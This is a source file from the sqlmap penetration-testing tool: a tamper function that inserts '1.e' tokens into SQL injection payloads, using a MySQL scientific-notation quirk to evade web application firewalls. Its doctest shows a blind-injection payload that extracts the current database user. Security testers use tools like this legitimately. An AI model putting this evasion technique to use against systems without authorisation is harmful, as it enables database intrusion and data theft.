#!/usr/bin/env python

"""
Copyright (c) 2006-2026 sqlmap developers (https://sqlmap.org)
See the file 'LICENSE' for copying permission
"""

import re

from lib.core.enums import PRIORITY
from lib.core.settings import IGNORE_SPACE_AFFECTED_KEYWORDS

__priority__ = PRIORITY.HIGHEST

def dependencies():
    pass

def tamper(payload, **kwargs):
    """
    Abuses MySQL scientific notation

    Requirement:
        * MySQL

    Notes:
        * Reference: https://www.gosecure.net/blog/2021/10/19/a-scientific-notation-bug-in-mysql-left-aws-waf-clients-vulnerable-to-sql-injection/

    >>> tamper('1 AND ORD(MID((CURRENT_USER()),7,1))>1')
    '1 AND ORD 1.e(MID((CURRENT_USER 1.e( 1.e) 1.e) 1.e,7 1.e,1 1.e) 1.e)>1'
    """

    if payload:
        payload = re.sub(r"[),.*^/|&]", r" 1.e\g<0>", payload)
        payload = re.sub(r"(\w+)\(", lambda match: "%s 1.e(" % match.group(1) if match.group(1).upper() not in IGNORE_SPACE_AFFECTED_KEYWORDS + ("FROM",) else match.group(0), payload)     # NOTE: (e.g.) MID and CAST don't work for sure

    return payload
